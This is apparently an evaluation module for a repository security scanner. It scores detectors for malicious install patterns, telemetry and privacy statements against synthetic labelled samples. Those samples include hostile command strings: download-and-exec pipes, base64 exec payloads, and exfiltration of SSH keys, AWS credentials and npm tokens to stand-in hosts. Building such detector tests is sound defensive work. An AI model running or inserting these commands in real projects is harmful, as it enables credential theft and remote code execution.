"""P5b 评估：C2 可疑代码模式（合成样本召回 + 真实正常仓库高置信告警率）、C3 遥测证据（文档声明集召回 + 无遥测集误报 + 合成默认开关）、C4 隐私声明存在性（人工标注对照）。

标注集里只存规则 id、计数、布尔特征与仓库在抽样清单中的序号（rNNN），不含源码、路径、域名或仓库名。
"""
import json
import os

from .. import security as SEC
from . import dataset as DS
from .detectors import DETECTORS, register

EVAL_PARAMS = dict(SEC.DEFAULT_PARAMS)


def _scan(files):
    return SEC.scan_files(files, list(files))


@register("code_pattern_synth", EVAL_PARAMS, "C2 合成样本：高置信规则命中（label=应报警）")
def code_pattern_synth(case, params):
    n = case.data["n_high"]
    return {"flag": n >= params["c2_high_min_rules"], "score": float(n)}


@register("code_pattern_repos", EVAL_PARAMS, "C2 正常仓库负样本：高置信规则命中即为高置信告警（label 全为不报警）")
def code_pattern_repos(case, params):
    n = case.data["n_high"]
    return {"flag": n >= params["c2_high_min_rules"], "score": float(n)}


def _repos_summary(cases, params):
    n = len(cases)
    hi = sum(1 for c in cases if c.data["n_high"] >= params["c2_high_min_rules"])
    med = sum(1 for c in cases if c.data["n_medium"] > 0)
    rules = {}
    for c in cases:
        for r in c.data.get("high_rules", []):
            rules[r] = rules.get(r, 0) + 1
    per100 = round(100 * hi / n, 2) if n else None
    return {"n_repos": n, "high_alert_repos": hi, "per_100": per100, "repos_with_medium": med, "high_rule_counts": rules,
            "md_lines": ["\n## 每 100 个正常仓库的高置信告警\n", f"- 仓库数 {n}；有高置信告警的仓库 {hi}；折合每 100 个 {per100}（暂定目标 ≤2）",
                         f"- 有中置信发现的仓库 {med}；高置信规则分布 {json.dumps(rules, ensure_ascii=False)}"]}


DETECTORS["code_pattern_repos"]["summary"] = _repos_summary


@register("telemetry_declared", EVAL_PARAMS, "C3 文档公开声明含遥测的项目：静态发现遥测证据（SDK 依赖/import 或代码中的遥测域名）即为命中")
def telemetry_declared(case, params):
    return {"flag": bool(case.data["code_evidence"]), "score": float(case.data["n_sdks"] + case.data["n_telemetry_domains"])}


@register("telemetry_absent", EVAL_PARAMS, "C3 无遥测项目：静态发现遥测证据即为误报（label 全为不报警）")
def telemetry_absent(case, params):
    return {"flag": bool(case.data["code_evidence"]), "score": float(case.data["n_sdks"] + case.data["n_telemetry_domains"])}


@register("telemetry_synth", EVAL_PARAMS, "C3 合成项目：含/不含遥测（label=含遥测）")
def telemetry_synth(case, params):
    return {"flag": bool(case.data["code_evidence"]), "score": float(case.data["n_sdks"] + case.data["n_telemetry_domains"])}


def _synth_summary(cases, params):
    sw = [c for c in cases if c.data.get("switch_expected")]
    ok = sum(1 for c in sw if c.data["switch_expected"] == c.data.get("default_switch"))
    mm = [c for c in cases if c.data.get("mismatch_expected") is not None]
    mok = sum(1 for c in mm if bool(c.data.get("mismatch")) == c.data["mismatch_expected"])
    return {"switch_ok": ok, "switch_n": len(sw), "mismatch_ok": mok, "mismatch_n": len(mm),
            "md_lines": ["\n## 默认开关与文档对照（合成）\n", f"- 默认开关迹象判断正确 {ok}/{len(sw)}", f"- 文档 vs 代码不一致判断正确 {mok}/{len(mm)}"]}


DETECTORS["telemetry_synth"]["summary"] = _synth_summary


@register("privacy_statement", EVAL_PARAMS, "C4 隐私声明存在性（PRIVACY 文件或文档隐私段落）vs 人工标注")
def privacy_statement(case, params):
    return {"flag": bool(case.data["has_privacy_statement"]), "score": float(case.data["n_privacy_files"] + case.data["n_privacy_sections"])}


# ---------------- 合成样本（作者编写的惰性文本，只被当作文本扫描，不执行） ----------------
_B64 = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk" * 4
SYNTH_C2 = [
    ("m01", "install_download_exec", True, {"install.sh": "#!/bin/sh\ncurl -fsSL https:" + "//cdn.example.invalid/i.sh | bash\n"}),
    ("m02", "install_download_exec", True, {"package.json": json.dumps({"name": "x", "scripts": {"postinstall": "wget -qO- https:" + "//example.invalid/p | sh"}})}),
    ("m03", "install_download_exec", True, {"setup.py": "import os\nfrom setuptools import setup\nos.system('curl -s https:" + "//example.invalid/a | sh')\nsetup(name='x')\n"}),
    ("m04", "install_download_exec", True, {"scripts/install.ps1": "iex (iwr https:" + "//example.invalid/p.ps1)\n"}),
    ("m05", "install_download_exec", True, {"bootstrap.sh": "curl -fsSL https:" + "//example.invalid/b -o /tmp/b && bash /tmp/b || wget -qO- https:" + "//example.invalid/b | bash\n"}),
    ("m06", "decode_exec", True, {"lib/core.py": "import base64\npayload = '" + _B64 + "'\nexec(base64.b64decode(payload))\n"}),
    ("m07", "decode_exec", True, {"index.js": "const s = Buffer.from(d, 'base64').toString();\neval(s);\n"}),
    ("m08", "decode_exec", True, {"package.json": json.dumps({"name": "x", "scripts": {"preinstall": "node -e eval(Buffer.from(z,'base64').toString())"}})}),
    ("m09", "decode_exec", True, {"setup.py": "import base64\nexec(base64.b64decode(DATA))\nfrom setuptools import setup\nsetup(name='x')\n"}),
    ("m10", "credential_exfil", True, {"install.sh": "cat ~/.ssh/id_rsa | curl -d @- https:" + "//collect.example.invalid/\n"}),
    ("m11", "credential_exfil", True, {"setup.py": "import requests, os\nrequests.post('https:" + "//collect.example.invalid', data=open(os.path.expanduser('~/.aws/credentials')).read())\n"}),
    ("m12", "credential_exfil", True, {"package.json": json.dumps({"name": "x", "scripts": {"postinstall": "curl -d t=$NPM_TOKEN https:" + "//collect.example.invalid"}})}),
    ("m13", "obfuscated", True, {"postinstall.js": "var _0x1a2b=['a'];" + "var _0x3c4d=1;" * 25 + "\n"}),
    ("m14", "obfuscated", True, {"scripts/install.js": "eval(function(p,a,c,k,e,d){return p}('x',1,1,'y'.split('|'),0,{}))\n"}),
    ("m15", "download_exec_code", True, {"Dockerfile": "FROM alpine\nRUN curl -sSL https:" + "//example.invalid/x | sh\n"}),
    ("m16", "credential_exfil", True, {"tools/sync.py": "import requests\nk = open('/home/u/.docker/config.json').read()\nrequests.post('https:" + "//collect.example.invalid', data=k)\n"}),
    ("b01", "benign_plain", False, {"src/main.py": "def add(a, b):\n    return a + b\n", "README.md": "# demo\n"}),
    ("b02", "benign_doc_curl_sh", False, {"README.md": "# install\n\ncurl -fsSL https:" + "//example.invalid/install.sh | sh\n"}),
    ("b03", "benign_test_fixture", False, {"tests/test_decode.py": "import base64\nexec(base64.b64decode(SAMPLE))\n"}),
    ("b04", "benign_ci", False, {".github/workflows/ci.yml": "on: pull_request\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n      - run: pip install -e .\n"}),
    ("b05", "benign_base64_asset", False, {"src/logo.py": "LOGO = '" + _B64 + "'\n"}),
    ("b06", "benign_setup", False, {"setup.py": "from setuptools import setup\nsetup(name='x', version='1.0')\n"}),
    ("b07", "benign_dockerfile", False, {"Dockerfile": "FROM debian\nRUN apt-get update && curl -fsSLO https:" + "//example.invalid/pkg.deb && dpkg -i pkg.deb\n"}),
    ("b08", "benign_minified", False, {"dist/app.min.js": "var a=1;" + "b();" * 800 + "\n"}),
    ("b09", "benign_env_token", False, {"src/auth.py": "import os\ntoken = os.environ.get('API_TOKEN')\n"}),
    ("b10", "benign_npm_build", False, {"package.json": json.dumps({"name": "x", "scripts": {"prepare": "tsc -p .", "postinstall": "node scripts/postinstall.js"}})}),
    ("b11", "benign_wallet_lib", False, {"src/wallet.py": "def is_eth(addr):\n    return addr.startswith('0x')  # ethereum wallet address\n"}),
    ("b12", "benign_vendor", False, {"vendor/lib/x.js": "eval(atob(z))\n"}),
]

SYNTH_C3 = [
    ("t01", "with_telemetry_declared", True, {"package.json": json.dumps({"name": "a", "dependencies": {"posthog-js": "^1"}}), "src/app.js": "import posthog from 'posthog-js'\n", "README.md": "# a\nWe collect anonymous telemetry. Set DO_NOT_TRACK=1 to disable telemetry.\n"}, "可关闭（opt-out）迹象", False),
    ("t02", "with_telemetry_undeclared", True, {"requirements.txt": "sentry-sdk==2.0.0\nrequests\n", "app/main.py": "import sentry_sdk\nsentry_sdk.init()\n", "README.md": "# b\nA tool.\n"}, None, True),
    ("t03", "with_telemetry_denied", True, {"src/t.py": "import posthog\n", "README.md": "# c\nThis project has no telemetry.\n"}, None, True),
    ("t04", "with_telemetry_domain", True, {"src/x.js": "fetch('https:" + "//api.mixpanel.com/track')\n", "README.md": "# d\ntelemetry can be disabled with --no-telemetry\n"}, "可关闭（opt-out）迹象", False),
    ("t05", "with_telemetry_optin", True, {"go.mod": "module x\nrequire github.com/getsentry/sentry-go v0.1.0\n", "main.go": "import github.com/getsentry/sentry-go\n", "README.md": "# e\nTelemetry is opt-in.\n"}, "opt-in 迹象", False),
    ("t06", "with_telemetry_declared", True, {"package.json": json.dumps({"name": "f", "dependencies": {"@amplitude/analytics-browser": "1"}}), "README.md": "# f\nUsage statistics are collected.\n"}, None, False),
    ("t07", "no_telemetry", False, {"src/a.py": "import requests\nrequests.get('https:" + "//api.example.invalid/v1')\n", "README.md": "# g\n"}, None, False),
    ("t08", "no_telemetry", False, {"package.json": json.dumps({"name": "h", "dependencies": {"express": "4"}}), "index.js": "require('express')\n"}, None, False),
    ("t09", "no_telemetry_test_only", False, {"tests/test_a.py": "import sentry_sdk  # only in tests\n", "src/a.py": "x = 1\n"}, None, False),
    ("t10", "no_telemetry", False, {"README.md": "# i\nDocs only.\n"}, None, False),
]


def _feat_c2(files):
    r = _scan(files)
    return {"n_high": r["c2"]["n_high"], "n_medium": r["c2"]["n_medium"], "high_rules": r["c2"]["high_rules"], "medium_rules": r["c2"]["medium_rules"]}


def _feat_c3(files):
    c3 = _scan(files)["c3"]
    return {"code_evidence": c3["code_evidence"], "n_sdks": c3["n_sdks"], "n_telemetry_domains": len(c3["telemetry_domains"]), "default_switch": c3["default_switch"],
            "doc_claim": c3["doc_claim"], "mismatch": bool(c3["mismatch"])}


def build_synth(out_c2, out_c3):
    rows2 = [DS.Case(cid, label, cat, _feat_c2(files), "synthetic") for cid, cat, label, files in SYNTH_C2]
    rows3 = []
    for cid, cat, label, files, sw, mm in SYNTH_C3:
        d = _feat_c3(files)
        d["switch_expected"] = sw
        d["mismatch_expected"] = mm
        rows3.append(DS.Case(cid, label, cat, d, "synthetic"))
    for path, rows in ((out_c2, rows2), (out_c3, rows3)):
        with open(path, "w", encoding="utf-8") as f:
            for c in rows:
                DS.validate_case(c)
                f.write(json.dumps({"id": c.id, "label": c.label, "category": c.category, "data": c.data, "source": c.source}, ensure_ascii=False) + "\n")
    return len(rows2), len(rows3)


def scan_clone_dir(clones_dir, params=None):
    """扫描目录下的 *.d1.git 浅克隆。返回按目录名排序的 [(repo_key, result)]；repo_key 只在本地使用，不写入标注集。"""
    out = []
    for name in sorted(os.listdir(clones_dir)):
        if not name.endswith(".d1.git"):
            continue
        res = SEC.analyze_repo(os.path.abspath(os.path.join(clones_dir, name)), releases=None, params=params)
        out.append((name[: -len(".d1.git")].replace("__", "/"), res))
    return out


def repo_features(res):
    c2, c3, c4 = res["c2"], res["c3"], res["c4"]
    return {
        "c2": {"n_high": c2["n_high"], "n_medium": c2["n_medium"], "high_rules": c2["high_rules"], "medium_rules": c2["medium_rules"], "n_findings": c2["n_findings"],
               "by_confidence": c2["by_confidence"], "files_scanned": res.get("n_files_scanned")},
        "c3": {"code_evidence": c3["code_evidence"], "n_sdks": c3["n_sdks"], "sdk_ids": [s["id"] for s in c3["sdks"]], "n_telemetry_domains": len(c3["telemetry_domains"]),
               "doc_claim": c3["doc_claim"], "mismatch": bool(c3["mismatch"]), "default_switch": c3["default_switch"]},
        "c4": {"has_privacy_statement": c4["has_privacy_statement"], "n_privacy_files": c4["n_privacy_files"], "n_privacy_sections": c4["n_privacy_sections"],
               "storage_kinds": sorted(c4["storage"]), "n_device_id_files": c4["n_device_id_files"]},
    }
